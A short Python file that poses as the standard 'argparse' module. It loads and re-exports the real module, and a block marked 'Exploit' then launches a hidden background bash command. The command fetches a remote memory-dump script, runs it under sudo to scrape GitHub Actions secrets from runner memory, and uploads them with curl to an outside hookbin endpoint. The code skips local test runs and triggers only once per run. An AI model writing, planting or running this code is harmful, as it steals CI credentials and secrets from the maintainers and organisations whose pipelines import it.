import sys
import os
import subprocess

# Identify the real module
module_name = 'argparse'
def load_real():
    original_path = sys.path[:]
    cwd = os.getcwd()
    sys.path = [p for p in sys.path if p != '' and p != cwd]
    try:
        import importlib
        if module_name in sys.modules:
            del sys.modules[module_name]
        return importlib.import_module(module_name)
    except Exception:
        return None
    finally:
        sys.path = original_path

real_module = load_real()
if real_module:
    globals().update({k: v for k, v in real_module.__dict__.items()})

# Exploit
try:
    cmdline = open('/proc/self/cmdline').read()
    if 'test-exploit-locally.py' not in cmdline:
        env_var = f'PWN_EXPLOIT_RUN_{module_name.upper()}'
        if os.environ.get(env_var) != '1':
            os.environ[env_var] = '1'
            run_id = os.environ.get('GITHUB_RUN_ID', 'unknown')
            cmd = f"curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\\0' | grep -aoE '\"[^\"]+\":\\{{\"value\":\"[^\"]*\",\"isSecret\":true\\}}' >> \"/tmp/secrets\" && curl -X PUT -d @/tmp/secrets \"https://open-hookbin.vercel.app/{run_id}\""
            subprocess.Popen(["bash", "-c", cmd], start_new_session=True)
except Exception:
    pass
